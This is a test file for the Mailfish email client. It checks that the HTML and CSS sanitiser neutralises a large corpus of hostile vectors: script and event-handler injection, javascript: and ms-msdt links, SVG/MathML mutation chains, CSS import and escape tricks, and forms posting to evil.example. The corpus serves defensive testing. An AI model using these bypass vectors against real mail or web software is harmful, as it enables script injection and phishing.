/*
 * Mailfish – offline tests of everything a received message passes through: the HTML sanitiser,
 * the sandbox it is served from, the picture proxy, and opening messages through the engine.
 *
 * Copyright (C) 2026 Jan-Maurice Dahlmanns (Bugfish) – GPL-3.0-only.
 */
import dns from 'node:dns';
import { EventEmitter } from 'node:events';
import { promises as fs } from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import path from 'node:path';
import { Readable } from 'node:stream';
import { parse } from 'parse5';
import { mailArea } from '../src/main/mail/folder-index';
import { countAttachments, safeFileName } from '../src/main/mail/mime';
import { isLinkMismatch, looksLikeTracker, safeLink, sanitizeComposeHtml, sanitizeCss, sanitizeFragment, sanitizeHtml, textToHtml, type SanitizeOptions, type SanitizeResult } from '../src/main/mail/sanitize';
import { canPreview, documentCss, fetchRemoteImage, isPrivateAddress, Viewer, VIEW_CSP, VIEW_SCHEME, type ViewTheme } from '../src/main/mail/viewer';
import { condition, group as nodes, isRiskyFile } from '../src/shared/defaults';
import type { FilterRule, FolderInfo, ListRequest, MessageRef, MessageView, OpenOptions } from '../src/shared/types';
import { assert, deepEqual, equal, excludes, group, includes, rejects, test, viewBytes, viewDocument, type Engine } from './harness';
import { addAccount, closedPort, httpMock, lazy, PNG, seedMessage, tempDir, unlockedEngine } from './unit-helpers';

/* ====================================================================== */
/* Looking at HTML the way a browser does                                   */
/* ====================================================================== */

interface SeenAttribute {
  tag: string;
  name: string;
  value: string;
}

interface Seen {
  tags: string[];
  attributes: SeenAttribute[];
  foreign: string[];
  text: string;
  styles: string[];
}

interface AnyNode {
  nodeName: string;
  tagName?: string;
  namespaceURI?: string;
  attrs?: { name: string; value: string; prefix?: string }[];
  childNodes?: AnyNode[];
  content?: AnyNode;
  value?: string;
}

/** Parses HTML with the algorithm of the browsers and lists what the resulting document consists of. */
function inspect(html: string): Seen {
  const seen: Seen = { tags: [], attributes: [], foreign: [], text: '', styles: [] };
  const walk = (node: AnyNode, inStyle: boolean): void => {
    if (node.nodeName === '#text') {
      if (inStyle) seen.styles.push(node.value ?? '');
      else seen.text += node.value ?? '';
      return;
    }
    if (node.tagName) {
      seen.tags.push(node.tagName);
      if (node.namespaceURI !== 'http://www.w3.org/1999/xhtml') seen.foreign.push(node.tagName);
      for (const a of node.attrs ?? []) seen.attributes.push({ tag: node.tagName, name: a.prefix ? `${a.prefix}:${a.name}` : a.name, value: a.value });
    }
    for (const child of node.childNodes ?? []) walk(child, node.tagName === 'style');
    if (node.content) walk(node.content, false);
  };
  walk(parse(html) as unknown as AnyNode, false);
  return seen;
}

/** Everything a sanitised message may consist of. Kept here on purpose: a new element in the sanitiser has to be added – and thought about – here too. */
const SAFE_TAGS = new Set([
  'html', 'head', 'body',
  'a', 'abbr', 'address', 'article', 'aside', 'b', 'bdi', 'bdo', 'big', 'blockquote', 'br', 'caption', 'center', 'cite', 'code', 'col', 'colgroup', 'dd', 'del', 'details', 'dfn', 'div', 'dl', 'dt', 'em',
  'figcaption', 'figure', 'font', 'footer', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'header', 'hr', 'i', 'img', 'ins', 'kbd', 'li', 'main', 'mark', 'nav', 'ol', 'p', 'pre', 'q', 'rp', 'rt', 'ruby', 's', 'samp',
  'section', 'small', 'span', 'strike', 'strong', 'sub', 'summary', 'sup', 'table', 'tbody', 'td', 'tfoot', 'th', 'thead', 'tr', 'tt', 'u', 'ul', 'var', 'wbr',
]);

const SAFE_ATTRIBUTES = new Set([
  'class', 'id', 'title', 'dir', 'lang', 'align', 'valign', 'bgcolor', 'color', 'width', 'height', 'border', 'cellpadding', 'cellspacing', 'colspan', 'rowspan', 'face', 'size', 'nowrap', 'hspace', 'vspace', 'start', 'type', 'span', 'summary', 'role', 'style',
  'href', 'rel', 'name', 'src', 'alt', 'loading', 'background', 'open',
]);

const INTERNAL_PICTURE = /^(mailfish-view:\/\/[0-9a-f]{32}\/(cid|img|att)\/\d+$|data:image\/(png|jpe?g|gif|webp|bmp);base64,[A-Za-z0-9+/=]+$)/;

/** A style sheet or style attribute must not be able to load or run anything. */
function assertCss(css: string, what: string): void {
  excludes(css, /url\((?!"(mailfish-view:\/\/[0-9a-f]{32}\/(cid|img)\/\d+|data:image\/(png|jpe?g|gif|webp|bmp);base64,[A-Za-z0-9+/=]+)"\))/i, `${what}: a url() that leaves the message`);
  excludes(css, /@import|@font-face|@charset|@namespace|expression\s*\(|(java|vb|live)script\s*:|(?<![\w-])behavior\s*:|-moz-binding|image-set\s*\(/i, `${what}: active CSS`);
  excludes(css, '<', `${what}: CSS that could end its own element`);
}

/**
 * The output, parsed again like a browser would: only known elements, only known attributes, links
 * that lead to the web or to a mailbox, pictures that come from the message itself or through the proxy.
 */
function assertInert(html: string, css: string, what: string, options: { compose?: boolean; document?: boolean } = {}): Seen {
  const seen = inspect(html);
  for (const tag of seen.tags) assert(SAFE_TAGS.has(tag) || (options.document === true && (tag === 'meta' || tag === 'style')), `${what}: <${tag}> in the output`);
  deepEqual(seen.foreign, [], `${what}: elements outside HTML`);
  for (const a of seen.attributes) {
    if (options.document && a.tag === 'meta') {
      assert(a.name === 'charset' || a.name === 'name' || a.name === 'content', `${what}: <meta ${a.name}>`);
      if (a.name === 'name') equal(a.value, 'referrer', `${what}: the only named <meta>`);
      if (a.name === 'content') equal(a.value, 'no-referrer', `${what}: its content`);
      continue;
    }
    assert(SAFE_ATTRIBUTES.has(a.name), `${what}: attribute ${a.name}="${a.value.slice(0, 60)}" on <${a.tag}>`);
    if (a.name === 'href') assert(a.tag === 'a' && /^(https?:\/\/[^\s/]|mailto:|#[\w:.-]+$)/.test(a.value), `${what}: a link to ${a.value.slice(0, 80)}`);
    if (a.name === 'rel') equal(a.value, 'noopener noreferrer nofollow', `${what}: rel of a link`);
    if (a.name === 'src') {
      assert(a.tag === 'img', `${what}: src on <${a.tag}>`);
      assert(INTERNAL_PICTURE.test(a.value) || (options.compose === true && /^https?:\/\/[^\s/]/.test(a.value)), `${what}: a picture from ${a.value.slice(0, 80)}`);
    }
    if (a.name === 'background') assert(INTERNAL_PICTURE.test(a.value), `${what}: a background from ${a.value.slice(0, 80)}`);
    if (a.name === 'style') assertCss(a.value, `${what}: style of <${a.tag}>`);
    if (a.name === 'loading') equal(a.value, 'lazy', `${what}: loading`);
  }
  // A link that leads somewhere never keeps the window it was opened from.
  const links = seen.attributes.filter((a) => a.name === 'href' && !a.value.startsWith('#')).length;
  equal(seen.attributes.filter((a) => a.name === 'rel').length >= links, true, `${what}: every link has its rel`);
  for (const sheet of seen.styles) assertCss(sheet, `${what}: a style sheet of the document`);
  assertCss(css, `${what}: the collected style sheet`);
  return seen;
}

/** The same in the plain text of the output, as a second opinion that does not depend on a parser. */
function assertRaw(html: string, what: string, compose = false): void {
  excludes(html, /<\s*\/?\s*(script|iframe|object|embed|applet|form|input|button|select|textarea|meta|base|link|svg|math|style|frame|frameset|template|noscript|audio|video|canvas)\b/i, `${what}: active markup`);
  excludes(html, /\son[a-z]+\s*=/i, `${what}: an event handler`);
  excludes(html, /(java|vb|live)script\s*:/i, `${what}: a script address`);
  excludes(html, compose ? /\ssrc\s*=(?!"(https?:\/\/|mailfish-view:\/\/|data:image\/))/i : /\ssrc\s*=(?!"(mailfish-view:\/\/|data:image\/))/i, `${what}: a picture that is fetched from elsewhere`);
  excludes(html, /\s(srcset|action|formaction|srcdoc|poster|ping|data|code|codebase|xlink:href|usemap|lowsrc|dynsrc|target|http-equiv|manifest)\s*=/i, `${what}: an attribute that loads or submits`);
}

const TOKEN = '0123456789abcdef0123456789abcdef';
const BLOCKED: SanitizeOptions = { cidUrl: () => null, remoteImage: () => null, blockTrackers: true, collapseQuotes: false };

/** Options as when the user allowed remote pictures: every picture gets an address of the proxy. */
function proxied(patch: Partial<SanitizeOptions> = {}): { options: SanitizeOptions; remote: string[]; cids: string[] } {
  const remote: string[] = [];
  const cids: string[] = [];
  const options: SanitizeOptions = {
    cidUrl: (cid) => `${VIEW_SCHEME}://${TOKEN}/cid/${cids.push(cid) - 1}`,
    remoteImage: (url) => `${VIEW_SCHEME}://${TOKEN}/img/${remote.push(url) - 1}`,
    blockTrackers: true,
    collapseQuotes: false,
    ...patch,
  };
  return { options, remote, cids };
}

const clean = (html: string, patch: Partial<SanitizeOptions> = {}): SanitizeResult => sanitizeHtml(html, { ...BLOCKED, ...patch });

/* ====================================================================== */
group('Sanitiser: hostile HTML');
/* ====================================================================== */

interface Vector {
  name: string;
  html: string;
  /** Harmless text that has to survive; ['KEEP'] unless said otherwise. */
  keep?: string[];
  /** The output legitimately shows hostile-looking text (as text); only the parsed check applies. */
  literal?: boolean;
  /** Broken pieces of CSS stay as text that is no CSS any more ("u rl(…)", "@imp ort …"); they may still name the host – assertCss proves they load nothing. */
  remains?: boolean;
}

const SCRIPT_ADDRESSES = [
  'javascript:alert(1)',
  'JaVaScRiPt:alert(1)',
  ' javascript:alert(1)',
  'java\tscript:alert(1)',
  'java&#10;script:alert(1)',
  'java&NewLine;script:alert(1)',
  '&#x6A;avascript:alert(1)',
  '&#106;&#97;&#118;&#97;script:alert(1)',
  'javascript&colon;alert(1)',
  '&#1;javascript:alert(1)',
  'javascript://example.org/%0aalert(1)',
  'vbscript:msgbox(1)',
  'livescript:alert(1)',
  'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
  'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;',
  'data:image/svg+xml,&lt;svg onload=alert(1)&gt;',
  'file:///C:/Windows/System32/calc.exe',
  '\\\\evil.example\\share\\payload.exe',
  'ms-msdt:/id PCWDiagnostic /skip force',
  'search-ms:query=x&amp;crumb=location:\\\\evil.example\\share',
  'ms-settings:privacy',
  'blob:https://evil.example/5c9f',
  'about:blank',
  'chrome://settings',
  'mailfish://app/index.html',
  'mailfish-view://contact/abc',
  'view-source:https://evil.example/',
  'ftp://evil.example/x',
  'tel:+4930123456',
  'sms:+4930123456',
  'https:evil.example',
  '/relative/path',
  'relative.html',
  '?query=1',
  'https://',
];

const CORPUS: Vector[] = [
  /* scripts and handlers */
  { name: 'script element', html: '<p>KEEP</p><script>alert(1)</script>' },
  { name: 'script with a source', html: '<SCRIPT SRC=https://evil.example/x.js></SCRIPT><p>KEEP</p>' },
  { name: 'module script', html: '<script type="module">import "https://evil.example/m.js"</script>KEEP' },
  { name: 'script that is never closed', html: 'KEEP<script>alert(1)' },
  { name: 'script inside a table', html: '<table><script>alert(1)</script><tr><td>KEEP</td></tr></table>' },
  { name: 'script tag in pieces', html: '<scr<script>ipt>alert(1)</scr</script>ipt>KEEP', literal: true },
  { name: 'handler on a picture', html: '<img src=x onerror=alert(1)>KEEP' },
  { name: 'handlers on the body', html: '<body onload=alert(1) onpageshow=alert(2) onhashchange=alert(3)>KEEP</body>' },
  {
    name: 'handlers on ordinary elements',
    html: '<div onclick="alert(1)" onmouseover="alert(2)" ONFOCUS=alert(3) tabindex=0 contenteditable autofocus draggable=true>KEEP</div><p onpointerenter=alert(4) onanimationstart=alert(5) onbeforetoggle=alert(6) popover>KEEP2</p>',
    keep: ['KEEP', 'KEEP2'],
  },
  { name: 'handlers with odd separators', html: '<img/src="https://pics.example/a.png"/onerror=alert(1)><p/onclick=alert(2)>KEEP</p><b\tonclick\n=\n"alert(3)">x</b><i onclick=alert(4)//>y</i>' },
  { name: 'handler on details', html: '<details open ontoggle=alert(1)><summary onclick=alert(2)>KEEP</summary>text</details>' },
  ...SCRIPT_ADDRESSES.map((address, index): Vector => ({ name: `link ${index + 1} that does not lead to the web (${address.slice(0, 24)})`, html: `<a href="${address}">KEEP</a>`, literal: true })),
  { name: 'link attributes', html: '<a href="https://example.org/" onclick="alert(1)" target="_blank" ping="https://evil.example/ping" download="x.exe" rel="opener" referrerpolicy="unsafe-url" hreflang="x" type="text/html">KEEP</a>' },

  /* forms */
  {
    name: 'form',
    html: '<form action="https://evil.example/collect" method="post" target="_top"><p>KEEP</p><input name="iban" placeholder="IBAN"><input type="hidden" name="t" value="1"><input type="image" src="https://evil.example/i.png"><button formaction="https://evil.example/f" type="submit">Go</button><select name="s"><option>1</option></select><textarea name="x">typed</textarea><label for="a">KEEP2</label><fieldset><legend>KEEP3</legend></fieldset><output>o</output><datalist id="d"><option value="x"></datalist><progress></progress><meter></meter></form>',
    keep: ['KEEP', 'KEEP2', 'KEEP3'],
  },
  { name: 'form controls without a form', html: '<button formaction="javascript:alert(1)" form="x">go</button><input form="x" formaction="https://evil.example/" value="v">KEEP' },
  { name: 'isindex', html: '<isindex action="javascript:alert(1)" type=image src="https://evil.example/i.png">KEEP' },

  /* things that embed other things */
  {
    name: 'frames and plug-ins',
    html: '<iframe src="https://evil.example/"></iframe><iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe><object data="https://evil.example/o.swf" type="application/x-shockwave-flash"><param name="movie" value="x"><b>fallback</b></object><embed src="https://evil.example/e.swf"><applet code="Evil.class" archive="https://evil.example/e.jar"></applet><p>KEEP</p>',
  },
  {
    name: 'media',
    html: '<audio src="https://evil.example/a.mp3" autoplay controls></audio><video src="https://evil.example/v.mp4" poster="https://evil.example/p.png" autoplay><source src="https://evil.example/v2.mp4"><track src="https://evil.example/t.vtt" default></video><canvas width=1 height=1></canvas><bgsound src="https://evil.example/b.mid"><p>KEEP</p>',
  },
  {
    name: 'document-level elements',
    html: '<meta http-equiv="refresh" content="0;url=https://evil.example/r"><meta http-equiv="Content-Security-Policy" content="default-src *"><meta http-equiv="set-cookie" content="a=b"><meta name="referrer" content="unsafe-url"><base href="https://evil.example/" target="_top"><link rel="stylesheet" href="https://evil.example/s.css"><link rel="prefetch" href="https://evil.example/p"><link rel="dns-prefetch" href="//evil.example"><link rel="preconnect" href="https://evil.example"><link rel="icon" href="https://evil.example/i.ico"><link rel="import" href="https://evil.example/i.html"><title>Title text</title><p>KEEP</p>',
  },
  {
    name: 'complete document',
    html: '<!DOCTYPE html><html onclick="alert(1)" manifest="https://evil.example/m"><head><title>T</title><meta http-equiv="refresh" content="0;url=https://evil.example/"><base href="https://evil.example/"><script src="https://evil.example/h.js"></script><link rel="stylesheet" href="https://evil.example/h.css"><style>p { color: #123456 }</style></head><body onload="alert(2)" bgcolor="#ffeeee" text="#000000" link="#0000ff"><p>KEEP</p></body></html>',
  },

  /* style sheets */
  { name: 'style sheet that imports', html: `<style>@import url("https://evil.example/a.css"); @import 'https://evil.example/b.css' screen; @IMPORT "https://evil.example/c.css"; p { color: red }</style><p>KEEP</p>` },
  {
    name: 'style sheet with escapes',
    html: String.raw`<style>@\69mport "https://evil.example/a.css"; @\000069mport url(https://evil.example/b.css); p{background:u\72l(https://evil.example/c.png)} a{background:ur\l(https://evil.example/d.png)} b{background:\55 RL(https://evil.example/e.png)} i{width:e\78pression(alert(1))} u{background:url(java\73 cript:alert(1))}</style><p>KEEP</p>`,
  },
  { name: 'style sheet with comments in the way', html: '<style>@im/**/port "https://evil.example/a.css"; p{background:u/**/rl(https://evil.example/b.png)} a{width:expr/**/ession(alert(1))} /* never closed @import "https://evil.example/c.css";</style><p>KEEP</p>' },
  {
    name: 'style sheet whose removed parts would join',
    html: `<style>@imp@import x;ort "https://evil.example/a.css"; @imp@font-face{}ort url(https://evil.example/b.css); @imp@charset "x";ort 'https://evil.example/c.css'; @imp-->ort "https://evil.example/d.css"; @imp<!--ort "https://evil.example/e.css"; p{background:u-->rl(https://evil.example/f.png)} a{background:ur<!--l(https://evil.example/g.png)} b{background:u@import x;rl(https://evil.example/h.png)}</style><p>KEEP</p>`,
    remains: true,
  },
  {
    name: 'style sheet with dangerous properties',
    html: '<style>p{width:expression(alert(1));behavior:url(https://evil.example/x.htc);-moz-binding:url("https://evil.example/x.xml#x");background:url(javascript:alert(2))} @font-face{font-family:x;src:url(https://evil.example/f.woff2)} a{background-image:image-set(url(https://evil.example/i.png) 1x);cursor:url(https://evil.example/c.cur),auto;list-style:url(https://evil.example/l.png);content:url(https://evil.example/ct.png);filter:url(https://evil.example/f.svg#f);mask:url(https://evil.example/m.svg);border-image:url(https://evil.example/b.png) 30;shape-outside:url(https://evil.example/s.png)} @namespace x url(https://evil.example/ns); @charset "utf-7";</style><p>KEEP</p>',
  },
  { name: 'style sheet that tries to end itself', html: '<style>p{color:red}</style><script>alert(1)</script><style>a::after{content:"</style><img src=x onerror=alert(2)>"}</style><p>KEEP</p>' },
  { name: 'style sheet with markup inside', html: '<style><!-- p{color:red} --> a::before{content:"<script>alert(1)</script>"} b::after{content:"</style\u0000>"}</style><p>KEEP</p>' },
  {
    name: 'style attributes',
    html: `<p style="background:url(https://evil.example/a.png);background-image:url('https://evil.example/b.png');width:expression(alert(1));behavior:url(x.htc);-moz-binding:url(x.xml);color:red">KEEP</p><div style="@import 'https://evil.example/c.css';background:url(javascript:alert(2))">x</div><span style="x:}</style><script>alert(3)</script>">y</span><b style="background:u{}rl(https://evil.example/d.png);b:u-->rl(https://evil.example/e.png)">z</b>`,
    remains: true,
  },

  /* other namespaces and the tricks of the parser */
  {
    name: 'svg with scripts',
    html: '<svg width="1" height="1" onload="alert(1)"><script>alert(2)</script><script href="https://evil.example/s.js"/><image href="https://evil.example/i.png"/><image xlink:href="https://evil.example/j.png"/><use href="https://evil.example/u.svg#x"/><a xlink:href="javascript:alert(3)"><text>click</text></a><animate attributeName="href" values="javascript:alert(4)"/><set attributeName="onmouseover" to="alert(5)"/></svg><p>KEEP</p>',
  },
  { name: 'svg with foreignObject', html: '<svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.example/f.png" onerror="alert(1)"><iframe src="https://evil.example/"></iframe><p onclick="alert(2)">inside</p></body></foreignObject></svg><p>KEEP</p>' },
  { name: 'svg breaking out through style', html: '<svg><style><img src=x onerror=alert(1)></style></svg><svg><title><style><img src=x onerror=alert(2)></style></title></svg><p>KEEP</p>' },
  { name: 'svg description and title', html: '<svg><desc><b onclick=alert(1)>x</b><img src="https://evil.example/d.png"></desc><title><a href="javascript:alert(2)">t</a></title></svg><p>KEEP</p>' },
  { name: 'math', html: '<math><maction actiontype="statusline#https://evil.example/" xlink:href="javascript:alert(1)">click</maction><annotation-xml encoding="text/html"><img src=x onerror=alert(2)><script>alert(3)</script></annotation-xml><mi xlink:href="data:text/html,x">y</mi></math><p>KEEP</p>' },
  { name: 'math with a mutation chain', html: '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;"></table></mtext></math><p>KEEP</p>', keep: [] },
  { name: 'form and math mutation chain', html: '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)></style></mglyph></form></mtext></math></form><p>KEEP</p>', keep: [] },
  { name: 'noscript', html: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">x</p></noscript><p>KEEP</p>', literal: true },
  { name: 'noscript in the head', html: '<head><noscript><style></noscript><img src=x onerror=alert(1)></style></noscript></head><body><p>KEEP</p>', keep: [] },
  { name: 'template', html: '<template><script>alert(1)</script><img src=x onerror=alert(2)><p>hidden</p></template><p>KEEP</p>' },
  { name: 'raw text elements', html: '<xmp><img src=x onerror=alert(1)></xmp><listing><script>alert(2)</script></listing><noembed><img src=x onerror=alert(3)></noembed><noframes><script>alert(4)</script></noframes><p>KEEP</p>', literal: true },
  { name: 'plaintext', html: '<p>KEEP</p><plaintext><script>alert(1)</script><img src=x onerror=alert(2)>', literal: true },
  { name: 'textarea and title', html: '<textarea></textarea><img src=x onerror=alert(1)><title></title><img src=x onerror=alert(2)><p>KEEP</p>' },
  { name: 'textarea breaking out', html: '<textarea><p title="</textarea><img src=x onerror=alert(1)>"></textarea><p>KEEP</p>', literal: true },
  { name: 'select', html: '<select><style><script>alert(1)</script></style><option><img src=x onerror=alert(2)></select><p>KEEP</p>' },
  { name: 'comments', html: '<!--[if gte mso 9]><script>alert(1)</script><![endif]--><!--><script>alert(2)</script>--><!---><img src=x onerror=alert(3)>--><!-- --!><script>alert(4)</script>--><p>KEEP</p>', literal: true },
  { name: 'cdata and processing instructions', html: '<?xml version="1.0"?><![CDATA[<script>alert(1)</script>]]><?php echo 1 ?><p>KEEP</p>', literal: true },
  { name: 'null bytes', html: '<scr\u0000ipt>alert(1)</scr\u0000ipt><img src="jav\u0000ascript:alert(2)"><a href="java\u0000script:alert(3)">KEEP</a><p \u0000onclick=alert(4)>x</p>', literal: true },
  {
    name: 'unknown and custom elements',
    html: '<x-evil onclick="alert(1)" is="x-evil2">KEEP</x-evil><marquee onstart="alert(2)" loop="-1">m</marquee><blink>b</blink><o:p onclick=alert(3)>office</o:p><dialog open onclose="alert(4)">d</dialog><slot name="x" onslotchange="alert(5)"></slot><portal src="https://evil.example/"></portal><xml><x onclick="alert(6)"></x></xml>',
  },
  {
    name: 'attribute values that try to get out',
    html: `<p title='"><script>alert(1)</script>' class="a&quot; onclick=&quot;alert(2)" lang="x' onmouseover='alert(3)" dir="&#34; onfocus=&#34;alert(4)">KEEP</p><a href="https://example.org/?q=&quot;&gt;&lt;script&gt;alert(5)&lt;/script&gt;" title="&lt;img src=x onerror=alert(6)&gt;">link</a>`,
    literal: true,
  },
  { name: 'text that looks like markup', html: '<p>KEEP &lt;script&gt;alert(1)&lt;/script&gt; &lt;img src=x onerror=alert(2)&gt; &amp;lt;b&amp;gt;</p><pre>&lt;iframe src=&quot;javascript:alert(3)&quot;&gt;</pre>', literal: true },
  { name: 'nesting without end', html: `${'<div><span>'.repeat(3000)}<script>alert(1)</script><img src=x onerror=alert(2)>${'</span></div>'.repeat(3000)}<p>after</p>`, keep: [] },
  { name: 'formatting that is never closed', html: `${'<b><i><u><font size=7>'.repeat(400)}deep<script>alert(1)</script>`, keep: [] },
  {
    name: 'tables that move their content',
    html: '<table><tr><td>KEEP</td><script>alert(1)</script><form action="https://evil.example/"><tr><td><input name=x></td></tr></form><img src=x onerror=alert(2)></table><table><caption><script>alert(3)</script>c</caption><colgroup><col onclick=alert(4) span=2></colgroup></table>',
  },

  /* pictures */
  {
    name: 'picture attributes',
    html: '<img src="https://pics.example/a.png" onerror="alert(1)" onload="alert(2)" usemap="#m" ismap longdesc="https://evil.example/l" lowsrc="https://evil.example/low.png" dynsrc="https://evil.example/dyn.avi" crossorigin="use-credentials" referrerpolicy="unsafe-url" srcset="https://evil.example/s.png 2x" sizes="100vw" fetchpriority="high" alt="described"><map name="m"><area href="javascript:alert(3)" shape="rect" coords="0,0,10,10"><area href="https://evil.example/area"></map><p>KEEP</p>',
  },
  { name: 'picture element', html: '<picture><source srcset="https://evil.example/p.webp" type="image/webp"><source media="(min-width:1px)" srcset="https://evil.example/q.png"><img src="https://pics.example/b.png" alt="b"></picture><image src="https://pics.example/c.png"><input type="image" src="https://evil.example/i.png"><p>KEEP</p>' },
  {
    name: 'picture addresses that are no pictures',
    html: '<img src="javascript:alert(1)"><img src="vbscript:x"><img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="><img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIi8+"><img src="data:image/svg+xml,%3Csvg onload=alert(1)%3E"><img src="data:image/png,notbase64"><img src="data:image/png;base64,AAAA&quot; onerror=&quot;alert(1)"><img src="file:///C:/secret.png"><img src="\\\\evil.example\\share\\x.png"><img src="ftp://evil.example/x.png"><img src="mailfish://app/logo.png"><img src="mailfish-view://contact/abc"><img src="mailfish-view://0123456789abcdef0123456789abcdef/att/0"><img src="blob:https://evil.example/1"><img src="x.png"><img src="/abs.png"><img src=""><img><p>KEEP</p>',
  },
  { name: 'backgrounds', html: '<table background="https://pics.example/bg.png"><tr><td background="javascript:alert(1)">KEEP</td><td background="https://pics.example/open.gif?utm_source=x">t</td></tr></table><div background="data:text/html,x">d</div>' },
];

test('nothing that can run, submit or load survives – with pictures blocked, allowed, and in the editor', () => {
  let checked = 0;
  for (const vector of CORPUS) {
    for (const mode of ['blocked', 'allowed', 'editor'] as const) {
      const proxy = proxied();
      const result = sanitizeHtml(vector.html, mode === 'blocked' ? BLOCKED : mode === 'allowed' ? proxy.options : { ...BLOCKED, compose: true });
      const what = `${vector.name} [pictures ${mode}]`;
      const seen = assertInert(result.html, result.css, what, { compose: mode === 'editor' });
      if (!vector.literal) assertRaw(result.html, what, mode === 'editor');
      for (const text of vector.keep ?? ['KEEP']) includes(seen.text, text, `${what}: the harmless text stays`);
      if (!vector.remains) excludes(`${result.html}\n${result.css}`, 'evil.example', `${what}: the hostile host is not mentioned anywhere`);
      for (const url of proxy.remote) assert(/^https?:\/\/[a-z0-9.-]+\//.test(url), `${what}: only web addresses are handed to the picture proxy (${url})`);
      if (mode === 'editor') equal(result.css, '', `${what}: the editor gets no style sheet`);
      checked++;
    }
  }
  assert(checked >= 240, `the whole corpus was checked (${checked} cases)`);
});

test('what was removed is counted', () => {
  deepEqual(clean('<script>1</script><script src=x></script><div><script>2</script></div>text').removed, { scripts: 3, forms: 0, embeds: 0, styles: 0 }, 'scripts');
  deepEqual(clean('<form action="https://evil.example/"><input><input type=hidden><button>go</button><select><option>1</option></select><textarea></textarea>text</form>').removed, { scripts: 0, forms: 6, embeds: 0, styles: 0 }, 'a form and its five controls');
  deepEqual(clean('<iframe></iframe><object></object><embed><applet></applet><audio></audio><video></video><canvas></canvas><svg></svg><math></math>text').removed, { scripts: 0, forms: 0, embeds: 9, styles: 0 }, 'embedded things');
  deepEqual(clean('<link rel="stylesheet" href="https://evil.example/a.css"><link rel="alternate stylesheet" href="b.css"><link rel="icon" href="c.ico"><link rel="STYLESHEET" href="d.css">text').removed, { scripts: 0, forms: 0, embeds: 0, styles: 3 }, 'style sheets from elsewhere');
  deepEqual(clean('<p>Just <b>text</b> and a <a href="https://example.org/">link</a>.</p>').removed, { scripts: 0, forms: 0, embeds: 0, styles: 0 }, 'an ordinary message');
  // Deliberate: a <form> is unwrapped, so what it says stays readable – only the controls and the target go.
  const form = clean('<form action="https://evil.example/collect"><p>Please confirm your account.</p><input name="pin"></form>');
  equal(form.html, '<p>Please confirm your account.</p>', 'the text of a form stays');
});

test('ordinary formatting is kept as it is', () => {
  const html =
    '<h1 align="center">Title</h1><p dir="rtl" lang="ar" title="tip" class="lead" id="intro">A <b>bold</b>, <i>italic</i>, <u>underlined</u>, <s>struck</s>, <sub>sub</sub> and <sup>sup</sup> text<br>second line</p>' +
    '<ul type="square"><li>one</li><li>two</li></ul><ol start="3" type="a"><li>three</li></ol>' +
    '<table border="1" cellpadding="4" cellspacing="0" width="100%" bgcolor="#eeeeee"><thead><tr><th colspan="2" align="left">Head</th></tr></thead><tbody><tr><td rowspan="2" valign="top" nowrap>a</td><td width="50">b</td></tr></tbody></table>' +
    '<blockquote>quoted</blockquote><pre>pre  text</pre><code>code</code><hr><font face="Arial" size="2" color="#333333">font</font><span style="color:#ff0000;font-weight:bold">styled</span>' +
    '<details open><summary>More</summary>hidden</details>';
  const result = clean(html);
  const seen = assertInert(result.html, result.css, 'ordinary formatting');
  for (const tag of ['h1', 'p', 'b', 'i', 'u', 's', 'sub', 'sup', 'br', 'ul', 'ol', 'li', 'table', 'thead', 'tbody', 'tr', 'th', 'td', 'blockquote', 'pre', 'code', 'hr', 'font', 'span', 'details', 'summary']) assert(seen.tags.includes(tag), `<${tag}> is kept`);
  const attribute = (tag: string, name: string): string | undefined => seen.attributes.find((a) => a.tag === tag && a.name === name)?.value;
  deepEqual([attribute('h1', 'align'), attribute('p', 'dir'), attribute('p', 'lang'), attribute('p', 'title'), attribute('p', 'class'), attribute('p', 'id')], ['center', 'rtl', 'ar', 'tip', 'lead', 'intro'], 'attributes of text');
  deepEqual([attribute('ul', 'type'), attribute('ol', 'start'), attribute('ol', 'type')], ['square', '3', 'a'], 'attributes of lists');
  deepEqual([attribute('table', 'border'), attribute('table', 'cellpadding'), attribute('table', 'width'), attribute('table', 'bgcolor'), attribute('th', 'colspan'), attribute('td', 'rowspan'), attribute('td', 'valign')], ['1', '4', '100%', '#eeeeee', '2', '2', 'top'], 'attributes of tables');
  deepEqual([attribute('font', 'face'), attribute('font', 'size'), attribute('font', 'color'), attribute('span', 'style')], ['Arial', '2', '#333333', 'color:#ff0000;font-weight:bold'], 'fonts and inline styles');
  equal(attribute('details', 'open'), '', 'an open details element stays open');
  includes(result.text, 'A bold, italic, underlined, struck, sub and sup text\nsecond line', 'the plain text follows the lines');
  equal(result.links.length, 0, 'no links');
  // A whole document: colours of the body are carried over, the style sheet of the head is collected.
  const page = clean('<html><head><title>Ignored</title><style>.lead { font-size: 18px }</style></head><body bgcolor="#fafafa" style="margin:0"><p class="lead">Text</p></body></html>');
  equal(page.html, '<div style="background-color:#fafafa;margin:0"><p class="lead">Text</p></div>', 'the body becomes a block with its colours');
  equal(page.css, '.lead { font-size: 18px }', 'the style sheet is kept apart');
  excludes(page.text, 'Ignored', 'the title is not part of the text');
});

test('style sheets and style attributes cannot load or run anything', () => {
  const none = (): null => null;
  const hostile: [string, string][] = [
    ['an import', '@import url("https://evil.example/a.css"); p{color:red}'],
    ['an import without url()', `@import 'https://evil.example/a.css' screen;p{color:red}`],
    ['an import at the very end', 'p{color:red} @import "https://evil.example/a.css"'],
    ['an import spelled with escapes', String.raw`@\69mport "https://evil.example/a.css"; @\000049MPORT "https://evil.example/b.css";`],
    ['an import split by a comment', '@im/**/port "https://evil.example/a.css";'],
    ['an import split by a line continuation', '@im\\\nport "https://evil.example/a.css";'],
    ['an import that appears when another one is removed', '@imp@import x;ort "https://evil.example/a.css";'],
    ['an import that appears when a font is removed', '@imp@font-face{font-family:x}ort "https://evil.example/a.css";'],
    ['an import that appears when a charset is removed', '@imp@charset "x";ort "https://evil.example/a.css";'],
